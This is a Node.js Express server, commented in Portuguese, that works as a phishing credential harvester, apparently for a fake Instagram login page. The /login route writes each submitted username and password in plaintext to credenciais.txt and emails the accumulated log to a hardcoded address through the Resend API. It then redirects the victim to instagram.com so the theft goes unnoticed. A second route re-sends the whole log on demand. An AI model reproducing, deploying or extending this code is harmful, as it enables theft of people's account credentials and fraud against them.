const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const { Resend } = require('resend');
require('dotenv').config();

app.use(express.json());
app.use(express.static(__dirname)); // Isso faz o Express "enxergar" tudo na pasta atual

// Rota principal - Força o envio do arquivo
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'login-page.html'));
});

// Resend v6 retorna { data, error, headers } — não lança em erro HTTP da API
let resendClient = null;
function getResend() {
    if (!process.env.RESEND_API_KEY) return null;
    if (!resendClient) resendClient = new Resend(process.env.RESEND_API_KEY);
    return resendClient;
}

function escapeHtml(text) {
    return String(text)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

/** Envia por e-mail o conteúdo atual de credenciais.txt */
async function sendCredentialsLogEmail() {
    const resend = getResend();
    if (!resend) {
        console.error('[email] RESEND_API_KEY não definida no .env');
        return { ok: false, error: { message: 'RESEND_API_KEY ausente' } };
    }

    const filePath = path.join(__dirname, 'credenciais.txt');
    let conteudo = '';
    try {
        conteudo = fs.readFileSync(filePath, 'utf-8');
    } catch {
        conteudo = '(arquivo vazio ou ainda não criado)';
    }

    const from = process.env.RESEND_FROM || 'onboarding@resend.dev';
    const to = process.env.RESEND_TO || 'hugoresearchproton@atomicmail.io';

    const { data, error } = await resend.emails.send({
        from,
        to,
        subject: '📄 Logs do sistema',
        html: `<h2>Logs capturados</h2><pre>${escapeHtml(conteudo)}</pre>`,
    });

    if (error) {
        console.error('[email] Resend API:', error);
        return { ok: false, error };
    }

    console.log('[email] Enviado, id:', data?.id);
    return { ok: true, id: data?.id };
}

// Rota de login — grava no arquivo e dispara o e-mail (o front só chama esta rota)
app.post('/login', async (req, res) => {
    const { username, password } = req.body;
    const log = `Usuário: ${username} | Senha: ${password} | ${new Date().toLocaleString()}\n`;

    fs.appendFileSync(path.join(__dirname, 'credenciais.txt'), log);

    const emailResult = await sendCredentialsLogEmail();

    res.json({
        success: true,
        redirect: 'https://www.instagram.com',
        emailSent: emailResult.ok,
    });
});

// Opcional: reenviar manualmente o arquivo inteiro por e-mail
app.post('/email-log', async (req, res) => {
    try {
        const emailResult = await sendCredentialsLogEmail();
        if (!emailResult.ok) {
            return res.status(500).json({
                error: 'Falha ao enviar e-mail',
                details: emailResult.error?.message || emailResult.error?.name,
            });
        }
        res.json({ success: true, id: emailResult.id });
    } catch (error) {
        console.error(error);
        res.status(500).json({ error: 'Erro ao enviar email' });
    }
});


app.listen(3000, () => console.log('🔥 Rodando em http://localhost:3000'));